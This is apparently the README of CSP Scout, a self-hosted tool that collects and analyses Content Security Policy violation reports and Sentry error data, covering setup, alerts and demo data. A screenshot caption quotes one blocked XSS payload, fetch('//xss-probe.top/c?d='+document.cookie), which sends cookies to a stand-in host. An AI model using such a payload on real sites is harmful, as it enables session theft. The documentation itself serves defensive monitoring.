<p align="center">
  <img src="docs/brand/social-preview.png" alt="CSP Scout: see what your CSP blocks" width="840">
</p>

# CSP Scout

[![CI](https://github.com/Saldio-Systems/csp-scout/actions/workflows/ci.yml/badge.svg?branch=main)](https://github.com/Saldio-Systems/csp-scout/actions/workflows/ci.yml)
[![Coverage backend](https://codecov.io/gh/Saldio-Systems/csp-scout/branch/main/graph/badge.svg?flag=backend)](https://codecov.io/gh/Saldio-Systems/csp-scout?flags%5B0%5D=backend)
[![Coverage frontend](https://codecov.io/gh/Saldio-Systems/csp-scout/branch/main/graph/badge.svg?flag=frontend)](https://codecov.io/gh/Saldio-Systems/csp-scout?flags%5B0%5D=frontend)
[![License: Apache-2.0](https://img.shields.io/badge/license-Apache--2.0-blue)](LICENSE)
<!-- ALL-CONTRIBUTORS-BADGE:START - Do not remove or modify this section -->
[![All Contributors](https://img.shields.io/badge/all_contributors-1-orange.svg?style=flat-square)](#contributors-)
<!-- ALL-CONTRIBUTORS-BADGE:END -->

<a href="https://buymeacoffee.com/achimgrolimund"><img src="https://img.buymeacoffee.com/button-api/?text=Buy%20me%20a%20coffee&emoji=%E2%98%95&slug=achimgrolimund&button_colour=FFDD00&font_colour=000000&font_family=Cookie&outline_colour=000000&coffee_colour=ffffff" alt="Buy me a coffee" height="40"></a>

CSP Scout collects, stores and analyzes Content Security Policy reports. It is self-hosted, privacy-friendly and live: you see which scripts, hosts and inline code your policy blocks, spot injected code such as card skimmers or XSS probes as soon as it appears, and triage what needs fixing. Roadmap and status: [PLAN.md](PLAN.md).

The user interface is available in English and German. It starts in your browser's language (English otherwise); change it in the user menu at the bottom of the sidebar.

![Dashboard: KPIs, violations over time with anomaly markers, blocked hosts and newly seen hosts](docs/screenshots/dashboard.png)

## What it shows

| | |
|---|---|
| ![Issues under investigation: a card skimmer and an XSS probe](docs/screenshots/issues.png) | ![Issue detail of a card skimmer on the checkout pages](docs/screenshots/issue-skimmer.png) |
| **Issues.** Identical violations are grouped. The demo shows a card skimmer (`cdn-analytics-stats.xyz`) on the checkout pages and an XSS probe (`xss-probe.top`) under investigation. | **Issue detail.** Hourly history, affected pages, browsers, environments and releases, the latest reports, and the team's comments. |
| ![Explorer with a report showing a blocked XSS payload](docs/screenshots/explorer-xss.png) | ![The complete dashboard](docs/screenshots/dashboard-full.png) |
| **Explorer.** Every report with filters and a detail drawer. Here the browser blocked `fetch('//xss-probe.top/c?d='+document.cookie)` on `/search`. | **Full dashboard.** Directives, violation types, pages, source files, mode, browser, device, environment and a weekly pattern. |

The screenshots show 14 days of generated demo data for `shop.example.com`, `www.example.com` and `app.example.com`.

## Architecture

| Part | Technology | Folder |
|---|---|---|
| Backend | Rust (axum) | `backend/` |
| Frontend | Nuxt 4 (SPA), served by nginx | `frontend/` |
| Edge proxy | Envoy: `/api/` and `/r/` go to the backend, everything else to the frontend | `deploy/envoy/` |
| Database | PostgreSQL 18 or newer (Compose runs 19) | – |
| Cache and realtime | Valkey | – |

How a CSP report travels from the browser into the database:

![A CSP report: accepted by the ingest handler, queued, written by a batch writer in one PostgreSQL transaction, then picked up by the alert dispatcher](docs/diagrams/ingest-flow.gif)

The diagram source is [`docs/diagrams/ingest-flow.sequence.json`](docs/diagrams/ingest-flow.sequence.json) (rendered with Archify).

Why it is built this way: [Architecture Decision Records](docs/adr/README.md).

## Quickstart (everything in containers)

```sh
cp .env.example .env           # set POSTGRES_PASSWORD
docker compose up -d --build   # or: podman compose up -d --build
```

- UI: http://localhost:8080 (for the login, see below)
- Health: http://localhost:8080/api/health
- Ready (DB and Valkey): http://localhost:8080/api/ready

On startup the backend waits for the database and Valkey by itself, retrying with backoff and logging the cause. It then applies the migrations.

For production (TLS, releases, Kubernetes): [docs/deployment.md](docs/deployment.md).

With [just](https://just.systems): `just up`, `just logs backend`, `just down`.
For Podman: `just compose="podman compose" up`.

## Sending CSP reports

On first start the backend creates the project `default` with an ingest key and logs its path once:

```sh
docker compose logs backend | grep report_uri     # "/r/<key>"
```

Add this path to your own website. Use both variants so that old and new browsers report:

```
Reporting-Endpoints: csp="https://cspscout.example.org/r/<key>"
Content-Security-Policy-Report-Only: default-src 'self'; script-src 'self' 'report-sample'; style-src 'self' 'report-sample'; report-uri https://cspscout.example.org/r/<key>; report-to csp
```

`'report-sample'` makes the browser include the first 40 characters of blocked inline code, `eval` and Trusted Types sinks in the report. csp-scout shows it as the script sample.

Accepted are `application/csp-report` (report-uri), `application/reports+json` (Reporting API) and `application/json`, up to 256 KB and 100 reports per request. The response is `204`, also for reports that are discarded because of `allowed_hosts`.

### Other report types

The same endpoint also takes these Reporting API types. Each one becomes an issue of its own type, and the explorer, the issue list and alert rules can filter by `report_type`:

| `report_type` | Header | What it reports | Browsers |
|---|---|---|---|
| `integrity` | `Integrity-Policy` / `Integrity-Policy-Report-Only` | Scripts loaded without an SRI `integrity` attribute (PCI DSS 6.4.3) | Chrome/Edge 138+, Firefox partly |
| `coep` | `Cross-Origin-Embedder-Policy(-Report-Only)` | Cross-origin resources without CORP or CORS | Chromium, Safari |
| `coop` | `Cross-Origin-Opener-Policy(-Report-Only)` | Navigations and `window.opener` access across the isolation boundary | Chromium, Safari |
| `permissions-policy` | `Permissions-Policy` | Code that uses a blocked feature (`camera`, `payment`, `geolocation`, …) | Chromium |

All of them report to an endpoint named in `Reporting-Endpoints`:

```
Reporting-Endpoints: csp="https://cspscout.example.org/r/<key>", default="https://cspscout.example.org/r/<key>"
Integrity-Policy-Report-Only: blocked-destinations=(script), endpoints=(csp)
Cross-Origin-Embedder-Policy-Report-Only: require-corp; report-to="csp"
Cross-Origin-Opener-Policy-Report-Only: same-origin; report-to="csp"
Permissions-Policy: camera=();report-to=csp, geolocation=(), payment=(self)
```

Permissions-Policy features without `report-to` report to the endpoint named `default`. Other types (`deprecation`, `intervention`, `crash`) are ignored; the response is still `204`. The decision is in [ADR 0025](docs/adr/0025-reporting-api-types-as-report-type.md).

Privacy: query strings, credentials and fragments are removed from all stored URLs (`KEEP_QUERY_STRINGS=true` keeps query strings). Before the page URL's query is removed, its `utm_source`, `utm_medium` and `utm_campaign` values are kept as filter fields and `utm_term` and `utm_content` as the tags `tag.utm_term` and `tag.utm_content`, each cut to 128 bytes ([ADR 0028](docs/adr/0028-keep-utm-values-of-page-urls.md)). The **Campaigns** page shows KPIs, top lists and a breakdown per campaign, source and medium for this traffic. IP addresses are never stored, only `HMAC(secret key, day, IP)`. The same visitor can be counted within one UTC day, but not across days.

## Sentry SDKs

CSP Scout accepts the official Sentry SDKs (epic #1, protocol notes in [docs/sentry](docs/sentry/README.md)). Copy the DSN of an ingest key from **Settings → Projects** and use it in place of the Sentry DSN:

```js
Sentry.init({ dsn: "https://<key>@cspscout.example.org/<project id>" })
```

Envelopes are authenticated, decompressed (`gzip`, `deflate`, `br`, `zstd`), rate-limited and answered as Sentry does. Error events become issues next to the CSP issues (grouping: [ADR 0016](docs/adr/0016-error-grouping-v1.md)). An error issue shows the exception chain with source lines, breadcrumbs, context, tag distribution and every event, and the logs of the same trace around it. Logs (`enableLogs: true`, `Sentry.logger.*`, `consoleLoggingIntegration`) have their own page: search in the message, filters on level, release, environment, trace and any attribute (`attr.<key>`), a histogram by level, live tail and CSV/JSON Lines export; they are kept 14 days (Settings → General). Sessions (`browserSessionIntegration`, on by default in `@sentry/browser`; request mode in server SDKs) feed the **Releases** page: crash-free sessions and users, adoption, crashes and errors per release, by environment, kept 13 months. User feedback (`feedbackIntegration`, `captureFeedback`, the old `user_report`) becomes an issue of type *Feedback* with its screenshot and a link to the error it was sent about ([ADR 0024](docs/adr/0024-release-health-and-user-feedback.md)). Traces (`tracesSampleRate`, `browserTracingIntegration`; transactions and span v2 alike) open as a waterfall with the errors and logs of the trace, linked from errors and logs. **Spans** shows count, average, p75 and p95 per operation and per description (SQL values and ids in URLs replaced), with the slowest spans of each; **Web Vitals** shows the p75 of LCP, INP, CLS, FCP and TTFB per page and release. Spans are kept 14 days (Settings → General). The other item types are accepted and dropped until their phase. SDK drop counts from `client_report` show up in `/metrics` (`cspscout_sentry_client_discarded_total`).

**Source maps.** Create an upload token under **Settings → Upload tokens** (analysts and admins; the token can only write for its projects and cannot read reports or errors, [ADR 0014](docs/adr/0014-project-scoped-upload-tokens.md)). Then, after a build with source maps:

```sh
export SENTRY_URL=https://cspscout.example.org SENTRY_AUTH_TOKEN=sntryu_… SENTRY_ORG=default SENTRY_PROJECT=<project slug>
npx @sentry/cli sourcemaps inject ./dist
npx @sentry/cli sourcemaps upload ./dist
```

Stack frames of later events show the original file, line, function and code. Only bundles with debug IDs count (`inject`, or the Sentry bundler plugins); release-based matching is not supported. Files are kept in the blob store ([ADR 0012](docs/adr/0012-blob-storage-via-object-store.md)): the `blob-data` volume, or an S3-compatible bucket with `S3_BUCKET` and `AWS_*` (see `.env.example`); several backend instances need S3. A map nobody used for 90 days is deleted. `scripts/sentry-demo` is a small app to try it. `scripts/policy-demo` (`just demo`) is a page that breaks its CSP and Permissions-Policy on purpose and sends the reports and a Sentry error to a local CSP Scout.

**Suspect commits.** An error issue can show which commits probably caused it: up to three commits that were new in the release the error first appeared in and changed a file of its stack trace. Create an upload token with the scope `releases:write` and send the commits of each release from CI, with the same variables as above:

```sh
npx @sentry/cli releases set-commits "$RELEASE" --local
```

`RELEASE` is the release name the SDK sends (`Sentry.init({ release })`). The job needs the Git history (GitHub Actions: `fetch-depth: 0` for `actions/checkout`). CSP Scout needs no access to the repository. It keeps the hash, author name, time, changed files and first line of the message for 90 days, never the author's e-mail address. The commits count for every project of the token, so use one token per project if release names such as `1.0` occur in several. Minified frames need source maps to match. See [ADR 0033](docs/adr/0033-suspect-commits-from-sentry-cli.md).

CSP reports that go to Sentry today only change the host: `report-uri https://cspscout.example.org/api/<project id>/security/?sentry_key=<key>&sentry_environment=prod` stores them like `/r/<key>` reports (`sentry_environment` and `sentry_release` become `env` and `release`).

Limits: 10 MiB per envelope after decompression, `RATE_LIMIT_SENTRY` items per minute per key and data category (default 60 000; above: `429` with `Retry-After` and `X-Sentry-Rate-Limits`), and the per-visitor `RATE_LIMIT_IP` shared with `/r/`.

Each project has a privacy level for Sentry data (admins only, audited, [ADR 0015](docs/adr/0015-per-project-privacy-levels.md)): `strict` (default) or `identified`. For feedback, `strict` drops the name and e-mail the user typed (the message and a screenshot the user attached are kept). For logs and spans, `strict` replaces `user.*` attributes by a hash of `user.id` and keeps SQL span names without their literals; at both levels network addresses, HTTP headers and attributes named like secrets (`password`, `token`, `cookie`, …) are dropped and URLs lose their query string. The message itself is stored as logged.

`python scripts/loadgen/loadgen.py --key <key> --project <id> --logs 100 --rate 10` sends 1 000 logs/s; the measured ceiling is in [ADR 0017](docs/adr/0017-logs-spans-and-sessions-in-postgresql.md).

## Local development

```sh
just dev-deps       # DB and Valkey in containers, on 127.0.0.1
just dev-backend    # cargo run, port 8080, credentials from .env, login root / root
just dev-frontend   # nuxt dev, port 3000, proxies /api to :8080
just test-db        # integration tests against the dev-deps DB and Valkey
```

`just dev-backend` listens on `127.0.0.1:8080` only and sets `DEV_ROOT_LOGIN=true`: on every start the backend sets the user `root` to the password `root`, admin, enabled and without a forced password change. Only debug builds (`cargo run`) that listen on a loopback address (`BIND_ADDR`) and use a local database (`PGHOST` is `127.0.0.1`, `localhost` or `::1`) honour this variable; release binaries, images, a backend reachable from the network and one pointed at a remote database ignore it.

Migrations live in `backend/migrations/`. They are plain SQL for PostgreSQL 18 or newer and are embedded in the binary. A new migration is a new file with a higher number; never change an existing one.

## External database

Compose runs PostgreSQL 19 in a container. To use your own PostgreSQL 18 or newer instead, set in `.env`:

```sh
PGHOST=db.example.org
PGSSLMODE=require
```

To start with an external database and without the local DB container: `docker compose up -d --scale db=0`.
The database user needs permission to create tables and the `pg_trgm` extension in its database (or an admin creates `pg_trgm` beforehand).

## Login and roles

On first start the backend creates the user `root` (admin). The password is `ROOT_PASSWORD` from `.env`; if that is empty, a random password is generated once and written to the log:

```sh
docker compose logs backend | grep -i password
```

It must be changed on first login. An admin creates further users under *Settings → Users*; each gets a one-time initial password.

| Role | May |
|---|---|
| Viewer | read the dashboard, explorer and issues, export |
| Analyst | additionally: set issue status, comment, save and share views, manage alert rules and ownership rules |
| Admin | additionally: users, projects, ingest keys, integrations, settings, audit log |

Security: passwords are hashed with Argon2id (64 MiB, 3 iterations) and need at least 12 characters and a zxcvbn score of 3 or more. The session cookie is `HttpOnly`, `SameSite=Strict` and `Secure` (with the `__Host-Http-` prefix) and ends with the browser session. On the server it expires after 8 hours idle and after 7 days at most. Write requests must come from the same origin. After 5 failed attempts per user (20 per IP) the login is locked with exponential backoff, for at most 15 minutes.

**Automation.** A service account (*Settings → Service accounts*, admins only) has tokens with scopes and configures projects, ingest keys, integrations, alert rules and settings without a user's password. See the [configuration API](docs/configuration-api.md) and [ADR 0030](docs/adr/0030-service-accounts-and-configuration-api.md).

Set `COOKIE_SECURE=false` only when the UI is reached over plain HTTP on a host other than `localhost` (a test VM, for example). Production runs over HTTPS.

## Using CSP Scout

- **Dashboard:** KPIs compared with the previous period, and a timeline by directive with anomaly markers (hours far above the 7-day mean) and markers where a new policy was first seen. Further panels show blocked hosts, newly seen hosts and scripts, the type of violation, affected pages and source files, browser, device, environment and a weekly pattern. Newly seen hosts are the most common sign of injected code. Click a value to filter by it; drag across the timeline to select a time range.
- **Filters:** field → operator → values from a pick list with counts, so you never have to type strings. Filters are part of the URL and can be shared. Noise (browser extensions and registered noise hosts) is hidden by default.
- **Explorer:** every report, with live insertion and a detail view (script sample, policy, raw JSON). Export to CSV or JSON. Saved views can be private or shared, and favorites appear in the sidebar.
- **Issues:** identical violations are grouped. You get triage status, regression detection (resolved and seen again), comments and bulk actions. CSP and integrity issues also get a **risk** (high, medium, low) with its reasons: lookalike hosts, code that sends data out, new hosts, sensitive pages, suspicious top-level domains. Sort or filter by it to see likely attacks first; admins set the words for sensitive pages under *Settings → Projects*.
- **Copy for LLM:** a button on reports, issues, log entries, traces and policies copies the case as a prompt for an LLM of your choice: what happened, why, whether it looks like an attack, and rules for a least-privilege fix. It is in the language of the UI. CSP Scout sends nothing itself. User IDs, contact data, query strings and unknown attributes are left out and email addresses are masked, but messages and code are copied, so check the text before you paste it into an external service.
- **Policies:** every distinct CSP your reports carried, checked for weaknesses (`'unsafe-inline'` without nonce or hash, broad or bypassable script sources, missing `object-src`, `base-uri`, `frame-ancestors` and more), with a history, a diff between two policies and the pages that still run report-only. New policies show as markers on the dashboard timeline.
- **Live:** new reports appear within 1–3 s. New issues and regressions show up as notifications.
- **Search:** `Ctrl+K` / `⌘K` opens the command palette (pages, views, open issues).

## Ownership rules

Analysts and admins set rules per project under *Settings → Ownership* that assign issues to a user. They apply when an issue is new, comes back or escalates, and only while nobody is assigned.

```text
# the last matching rule wins
path:src/checkout/* anna
module:shop.cart.* anna
url:*/account/* ben
tags.team:payments ben
tags.browser:"Mobile Safari" ben
```

`path:` looks at the application's own stack frames and at the source file of a violation, from any folder on, so `src/checkout/*` also matches `https://shop.example.com/src/checkout/pay.js`. `url:`, `module:` and `tags.NAME:` match the whole value. `*` stands for any text, `?` for one character, and upper and lower case are the same. Rules look at the latest event of an issue, or at its latest 20 reports.

A pasted **CODEOWNERS** file works too, below your own rules. Choose once which user stands behind each name in it. CSP Scout does not know where your repository starts in a file name, so `/docs/` matches a `docs` folder at any depth. See [ADR 0032](docs/adr/0032-ownership-rules-applied-by-the-dispatcher.md).

## Alerts

CSP Scout sends a message when something matters. An admin adds **integrations** under *Settings → Integrations*; analysts add **alert rules** per project under *Settings → Alerts* (or *Create alert* in the explorer, which takes the current filter). A rule sends to one or more integrations at once.

| Trigger | Fires when |
|---|---|
| New issue | a violation is seen for the first time in the project |
| Regressed issue | a resolved issue fires again |
| High-risk issue | the risk of an issue reaches *high* for the first time; not for archived issues |
| Escalating issue | an issue gets far more events in 60 minutes than in its previous week; at most once per issue in 24 hours |
| New blocked host | a blocked host appears for the first time in the project |
| Threshold | more than N reports match the filter within W minutes; one message when it starts, one when it ends |
| Volume anomaly | an hour has far more reports than the same hour on the previous 7 days; checked once per hour |

Events found in the same 10 s are bundled into one message per rule and integration (email integrations can collect longer, see *Email* below), and each integration sends at most `ALERT_MAX_PER_HOUR` (default 30) messages per hour. Messages contain the project, directive, blocked kind, hosts and counts, never paths, URLs, samples or query strings. With `PUBLIC_URL` set, they link back to the issue or explorer. Failed deliveries are retried after 30 s, 2, 10 and 30 minutes and 1 hour; the delivery log of each rule and integration shows what was sent.

Setup:

1. Set `SECRETS_KEY` in `.env` (`openssl rand -base64 32`) and keep it with your backups. Tokens and signing secrets are stored encrypted with it and never shown again.
2. Set `PUBLIC_URL` to the address of the UI.
3. Add an integration and click *Send test*.

**ntfy** ([ntfy.sh](https://ntfy.sh) or self-hosted): server URL, topic, optional access token or username and password. On ntfy.sh anyone who knows a topic can read it: use a hard-to-guess topic or a token. To try it locally: `docker run -p 8090:80 binwiederhier/ntfy serve`, server `http://localhost:8090`.

**Webhook:** a `POST` with JSON (`"version": 1`, `trigger`, `state`, `severity`, `title`, `body`, `url`, `project`, `rule`, `items`, `total`), signed per [Standard Webhooks](https://www.standardwebhooks.com/). The signing secret (`whsec_…`) is shown once when the integration is created. Verify a request like this:

```python
import base64, hashlib, hmac
def verify(secret, headers, body):
    key = base64.b64decode(secret.removeprefix("whsec_"))
    signed = f"{headers['webhook-id']}.{headers['webhook-timestamp']}.{body}".encode()
    expected = base64.b64encode(hmac.new(key, signed, hashlib.sha256).digest()).decode()
    return any(hmac.compare_digest(f"v1,{expected}", s) for s in headers["webhook-signature"].split())
```

`webhook-id` stays the same on retries, so receivers can drop duplicates. An optional auth header (e.g. `Authorization: Bearer …`) is sent as well. Integration targets are not restricted: an admin can point them at internal addresses (see [ADR 0010](docs/adr/0010-alerting-integrations-rules-and-outbox.md)).

**Email:** plain-text mails through the SMTP server in the environment, to 1–20 addresses per integration. All recipients are in `To` and see each other; anyone who no longer wants the mails asks an admin to remove the address (the footer of every mail says so). With a **digest** of N minutes (5 to 1440), the first alert starts the window and everything that follows within it goes out as one mail. Set up the server in `.env`, then add an *Email* integration and click *Send test*:

```sh
SMTP_HOST=smtp.example.org
SMTP_PORT=587                  # default: 587 for starttls, 465 for tls, 25 for none
SMTP_TLS=starttls              # starttls, tls (implicit TLS) or none (local relay only)
SMTP_USERNAME=cspscout         # optional, together with SMTP_PASSWORD
SMTP_PASSWORD=...
SMTP_FROM=CSP Scout <cspscout@example.org>
```

A permanent SMTP error (5xx, e.g. an unknown recipient) fails the delivery at once; everything else is retried like other deliveries. In development, `just dev-deps` starts [Mailpit](https://mailpit.axllent.org/) and `just dev-backend` sends to it; the inbox is at http://127.0.0.1:8025. See [ADR 0026](docs/adr/0026-email-alerts-via-smtp-from-the-environment.md).

## Sender metadata

Besides the CSP report, CSP Scout stores what the browser sends along: the user agent (browser with version, operating system, device type), `Accept-Language`, and for the Reporting API the upload delay (`age`). A website adds its own attributes as a query on the report URL:

```
report-uri https://cspscout.example.org/r/<key>?env=prod&release=1.4.2&team=shop
```

`env` and `release` are dedicated fields. All others (up to 10, keys `a–z0–9_.-`) become tags in the filter ("Tag team").

## The UI monitors itself

The UI is served with a strict CSP: `script-src 'self'` plus hashes of the few inline scripts, computed at build time. It reports violations to the built-in project **CSPScout UI** (key `cspscout-ui-reports`). To turn this off, revoke that key under *Settings → Projects*.

## Deployment

How to run CSP Scout in production, with Compose on a server, without containers, or on Kubernetes and OpenShift, and how to back it up and upgrade it: [docs/deployment.md](docs/deployment.md).

## Load and demo data

```sh
python scripts/loadgen/loadgen.py --url http://localhost:8080 --key <ingest key> --rate 20 --duration 300 --skimmer --xss --spike 20
```

The generator sends a realistic mix: analytics and font hosts, inline code, eval, browser extensions (noise), report-only and enforce, legacy and Reporting API formats, several browsers and devices, and an occasional new origin. `--skimmer` simulates a card skimmer on checkout pages, `--xss` an XSS probe on the search page, `--spike` a burst every minute. It needs only the Python standard library.

### Load test

```sh
./scripts/loadtest/run.sh                      # Linux/macOS: 5 min, 2000 ingest req/s + 10 dashboard queries/s
./scripts/loadtest/run.sh -IngestRate 5000 -Duration 2m
```

```powershell
./scripts/loadtest/run.ps1                     # Windows, same parameters
./scripts/loadtest/run.ps1 -IngestRate 5000 -Duration 2m
```

`just loadtest <args>` picks the right script. `run.sh` also accepts `--duration 2m --ingest-rate 5000 --query-rate 20 --keep`. It needs bash, curl and Podman. With rootless Podman on Linux, enable the API socket first: `systemctl --user enable --now podman.socket`.

The script starts Prometheus, Grafana and the Podman exporter. It then runs the k6 test (`scripts/loadtest/k6.js`) on a fresh database. Measured are:

- **RED:** Envoy, per endpoint
- **Ingest pipeline:** `/metrics` on the backend
- **Database, read vs. write:** dashboard query latency and failures, write throughput and time per batch, database CPU and disk
- **CPU, RAM, disk and network per container:** Podman exporter

Every series carries the label `engine`. Results:

- Grafana (http://127.0.0.1:3000, dashboard "CSPScout Load Test"): select a time range covering the run
- `scripts/loadtest/results/compare.md`: result table
- `scripts/loadtest/results/<engine>-k6.json`: the client's view

Monitoring keeps running after the test. Stop it with `podman compose -f compose.yaml -f scripts/loadtest/compose.loadtest.yaml down`.

## Brand

Logo, mark and app icon are in [`docs/brand/`](docs/brand/) as SVG, with light and dark variants. The social preview image is `docs/brand/social-preview.png` (English) and `docs/brand/social-preview-de.png` (German). The favicon set (`.ico`, SVG, Apple touch icon, web manifest icons) is in `frontend/public/`.

## Contributing

Contributions are welcome. Open an issue first, claim it, branch from it and send a pull request; test coverage must not decrease. The details are in [CONTRIBUTING.md](CONTRIBUTING.md).

## Contributors

Thanks to everyone who has contributed to CSP Scout. The list is generated from [`.all-contributorsrc`](.all-contributorsrc); [CONTRIBUTING.md](CONTRIBUTING.md#add-yourself-to-the-contributors) says how to add yourself.

<!-- ALL-CONTRIBUTORS-LIST:START - Do not remove or modify this section -->
<!-- prettier-ignore-start -->
<!-- markdownlint-disable -->
<table>
  <tbody>
    <tr>
      <td align="center" valign="top" width="14.28%"><a href="https://github.com/AchimGrolimund"><img src="https://avatars.githubusercontent.com/u/22026079?v=4&size=100" width="100px" height="100px" alt="Achim Grolimund"/><br /><sub><b>Achim Grolimund</b></sub></a><br /><a href="https://github.com/Saldio-Systems/csp-scout/commits?author=AchimGrolimund" title="Code">💻</a> <a href="https://github.com/Saldio-Systems/csp-scout/commits?author=AchimGrolimund" title="Documentation">📖</a> <a href="#infra-AchimGrolimund" title="Infrastructure (Hosting, Build-Tools, etc)">🚇</a> <a href="#maintenance-AchimGrolimund" title="Maintenance">🚧</a> <a href="https://github.com/Saldio-Systems/csp-scout/commits?author=AchimGrolimund" title="Tests">⚠️</a></td>
    </tr>
  </tbody>
</table>

<!-- markdownlint-restore -->
<!-- prettier-ignore-end -->

<!-- ALL-CONTRIBUTORS-LIST:END -->

## License

Apache-2.0, see [LICENSE](LICENSE) and [NOTICE](NOTICE).
